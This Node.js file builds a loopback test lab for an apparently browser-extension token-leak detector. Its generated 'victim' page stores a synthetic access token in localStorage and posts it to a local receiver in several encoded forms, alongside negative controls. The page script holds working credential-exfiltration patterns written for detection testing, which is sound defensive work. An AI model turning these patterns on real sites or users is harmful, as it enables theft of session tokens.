import http from "node:http";
import { pathToFileURL } from "node:url";

export const DEMO_DUMMY_TOKEN = "tt-demo-access+token/7f9a1b2c3d4e5f6g7h8i9j0k";

function redactSafeRoute(rawUrl) {
  let routePath = "/";
  try {
    routePath = new URL(rawUrl || "/", "http://127.0.0.1").pathname;
  } catch {}
  if (routePath.startsWith("/collect/")) {
    return "/collect/[redacted-segment]";
  }
  return routePath;
}

export function buildVictimHtml(receiverOrigin) {
  const similarToken = `${DEMO_DUMMY_TOKEN.slice(0, -1)}Z`;
  return `<!doctype html>
<html><head><meta charset="utf-8"><title>TokenTrace Exposure Replay Lab (Track A)</title>
<style>body{font:16px system-ui;max-width:780px;margin:40px auto;padding:0 20px;background:#f4f6f3;color:#172018}main{background:white;border:1px solid #d8e0d8;border-radius:14px;padding:28px}h2{font-size:15px;margin:20px 0 6px}button{padding:9px 13px;margin:6px 6px 0 0;border:0;border-radius:8px;background:#25351f;color:white;cursor:pointer}button.secondary{background:#465446}code{background:#edf1eb;padding:3px 6px;border-radius:4px}.note{color:#536153;font-size:14px}.lab-bar{background:#edf1eb;border-radius:8px;padding:10px 12px;margin:12px 0;font-size:13px}</style></head>
<body><main><h1>TokenTrace Exposure Replay Lab — Track A (Loopback)</h1>
<p>This local-only page uses a <strong>synthetic canary credential</strong>. Loopback traffic stays on 127.0.0.1 and is never attributed to Docker Zeek.</p>
<div class="lab-bar">Credential source: <code>localStorage.access_token</code> · Lab session: <code id="labSessionId">pending</code></div>
<h2>Core &amp; Track A Replay Scenarios</h2>
<button id="leakQuery">Query exposure (P1)</button>
<button id="leakJson">JSON body exposure (P2)</button>
<button id="leakEncoded">Form body exposure (P3)</button>
<button id="leakBase64">Base64 exposure</button>
<button id="leakPath">Path segment exposure</button>
<button id="leakCors">CORS preflight + POST exposure</button>
<button id="runTrackAReplay">Run Track A replay sequence</button>
<h2>Negative Controls &amp; Safety Bounds</h2>
<button id="leakBinary" class="secondary">P4: Oversized binary (100 KiB + 1 B)</button>
<button id="safe" class="secondary">P5: Unrelated telemetry</button>
<button id="leakSimilar" class="secondary">P8: Similar non-matching value</button>
<button id="leakMalformedJson" class="secondary">P9: Malformed JSON</button>
<p id="result" class="note">Load the TokenTrace extension, enable monitoring for this tab, then run a simulation.</p>
<script>
const dummyTokenValue = ${JSON.stringify(DEMO_DUMMY_TOKEN)};
const similarTokenValue = ${JSON.stringify(similarToken)};
localStorage.setItem('access_token', dummyTokenValue);
const receiver = ${JSON.stringify(`${receiverOrigin}/collect`)};
const result = document.getElementById('result');
const sessionEl = document.getElementById('labSessionId');
const labSessionId = (crypto && crypto.randomUUID) ? crypto.randomUUID() : ('lab-' + Date.now());
sessionEl.textContent = labSessionId;

function toBase64(str) {
  const bytes = new TextEncoder().encode(str);
  let bin = '';
  for (const b of bytes) bin += String.fromCharCode(b);
  return btoa(bin);
}
function toBase64Url(str) {
  return toBase64(str).replace(/\\+/g, '-').replace(/\\//g, '_').replace(/=+$/g, '');
}

async function sendQuery() {
  await fetch(receiver + '?token=' + encodeURIComponent(dummyTokenValue), {method:'GET'});
  result.textContent = 'Query parameter simulation sent. Expected: exposure alert unless receiver is trusted.';
}
async function sendJson() {
  await fetch(receiver, {method:'POST', headers:{'Content-Type':'application/json'}, body:JSON.stringify({event:'demo',nested:{session:dummyTokenValue}})});
  result.textContent = 'JSON body simulation sent. Expected: exposure alert unless receiver is trusted.';
}
async function sendForm() {
  const body = new URLSearchParams({event:'demo', token:dummyTokenValue});
  await fetch(receiver, {method:'POST', headers:{'Content-Type':'application/x-www-form-urlencoded'}, body});
  result.textContent = 'URL-encoded form simulation sent. Expected: exposure alert unless receiver is trusted.';
}
async function sendBase64() {
  await fetch(receiver, {method:'POST', headers:{'Content-Type':'application/json'}, body:JSON.stringify({event:'demo-base64',encoded:toBase64(dummyTokenValue)})});
  result.textContent = 'Base64 simulation sent. Expected: exposure alert unless receiver is trusted.';
}
async function sendPath() {
  await fetch(receiver + '/' + toBase64Url(dummyTokenValue), {method:'GET'});
  result.textContent = 'URL path segment simulation sent. Expected: exposure alert unless receiver is trusted.';
}
async function sendCors() {
  await fetch(receiver, {method:'POST', headers:{'Content-Type':'application/json','X-TokenTrace-Replay':'track-a'}, body:JSON.stringify({event:'demo-cors',session:dummyTokenValue})});
  result.textContent = 'Preflighted CORS POST simulation sent (OPTIONS preflight + POST).';
}

document.getElementById('leakQuery').onclick = sendQuery;
document.getElementById('leakJson').onclick = sendJson;
document.getElementById('leakEncoded').onclick = sendForm;
document.getElementById('leakBase64').onclick = sendBase64;
document.getElementById('leakPath').onclick = sendPath;
document.getElementById('leakCors').onclick = sendCors;
document.getElementById('runTrackAReplay').onclick = async () => {
  await sendQuery();
  await sendJson();
  await sendForm();
  await sendBase64();
  await sendPath();
  await sendCors();
  result.textContent = 'Track A replay sequence completed (6 exposure scenarios; session ' + labSessionId + ').';
};
document.getElementById('leakBinary').onclick = async () => {
  const payload = new Uint8Array(100 * 1024 + 1);
  payload.fill(0xff);
  payload[0] = 0x00;
  const tokenBytes = new TextEncoder().encode(dummyTokenValue);
  payload.set(tokenBytes, 16);
  await fetch(receiver, {method:'POST', headers:{'Content-Type':'application/octet-stream'}, body:payload});
  result.textContent = 'P4 oversized binary simulation sent (100 KiB + 1 B). Expected: no alert.';
};
document.getElementById('safe').onclick = async () => {
  await fetch(receiver, {method:'POST', headers:{'Content-Type':'application/json'}, body:JSON.stringify({event:'heartbeat',count:1})});
  result.textContent = 'P5 benign telemetry sent. Expected: no alert.';
};
document.getElementById('leakSimilar').onclick = async () => {
  await fetch(receiver, {method:'POST', headers:{'Content-Type':'application/json'}, body:JSON.stringify({event:'demo',session:similarTokenValue})});
  result.textContent = 'P8 similar non-matching value sent. Expected: no alert.';
};
document.getElementById('leakMalformedJson').onclick = async () => {
  const broken = '{"event":"demo","session":' + JSON.stringify(dummyTokenValue);
  await fetch(receiver, {method:'POST', headers:{'Content-Type':'application/json'}, body:broken});
  result.textContent = 'P9 malformed JSON sent. Expected: no crash and no alert.';
};
</script></main></body></html>`;
}

export function createDemoServers({ victimPort = 4173, receiverPort = 4174, log = console.log } = {}) {
  let activeReceiverOrigin = `http://127.0.0.1:${receiverPort}`;
  let activeVictimOrigin = `http://127.0.0.1:${victimPort}`;

  function corsHeadersForRequest(req) {
    const reqOrigin = typeof req.headers.origin === "string" ? req.headers.origin : "";
    const allowOrigin = reqOrigin === activeVictimOrigin ? activeVictimOrigin : activeVictimOrigin;
    return {
      "Access-Control-Allow-Origin": allowOrigin,
      "Access-Control-Allow-Methods": "GET, POST, OPTIONS",
      "Access-Control-Allow-Headers": "Content-Type, X-TokenTrace-Replay",
      "Vary": "Origin"
    };
  }

  const victim = http.createServer((req, res) => {
    res.writeHead(200, { "Content-Type": "text/html; charset=utf-8" });
    res.end(buildVictimHtml(activeReceiverOrigin));
  });

  const receiver = http.createServer((req, res) => {
    const cors = corsHeadersForRequest(req);
    if (req.method === "OPTIONS") {
      res.writeHead(204, cors);
      return res.end();
    }
    let bytes = 0;
    req.on("data", chunk => { bytes += chunk.length; });
    req.on("end", () => {
      const safeRoute = redactSafeRoute(req.url);
      // Deliberately log only safe metadata (never the body, query string, path canary, or dummy token).
      log(`[demo receiver] ${req.method} ${safeRoute} · ${bytes} bytes received · body/query/canary not logged`);
      res.writeHead(204, cors);
      res.end();
    });
  });

  async function start() {
    await new Promise((resolve, reject) => {
      receiver.once("error", reject);
      receiver.listen(receiverPort, "127.0.0.1", resolve);
    });
    const actualReceiverPort = receiver.address().port;
    activeReceiverOrigin = `http://127.0.0.1:${actualReceiverPort}`;

    await new Promise((resolve, reject) => {
      victim.once("error", reject);
      victim.listen(victimPort, "127.0.0.1", resolve);
    });
    const actualVictimPort = victim.address().port;
    activeVictimOrigin = `http://127.0.0.1:${actualVictimPort}`;
    return {
      victimOrigin: activeVictimOrigin,
      receiverOrigin: activeReceiverOrigin
    };
  }

  async function close() {
    await Promise.all([
      new Promise(resolve => victim.close(() => resolve())),
      new Promise(resolve => receiver.close(() => resolve()))
    ]);
  }

  return { victim, receiver, start, close };
}

const isMain = process.argv[1] && pathToFileURL(process.argv[1]).href === import.meta.url;
if (isMain) {
  const victimPort = Number(process.argv[2] || process.env.TOKENTRACE_VICTIM_PORT || 4173);
  const receiverPort = Number(process.argv[3] || process.env.TOKENTRACE_RECEIVER_PORT || 4174);
  const demo = createDemoServers({ victimPort, receiverPort });
  const { victimOrigin, receiverOrigin } = await demo.start();
  console.log(`Victim demo: ${victimOrigin}`);
  console.log(`Receiver demo: ${receiverOrigin} (body, query, and path canary are never logged)`);
}
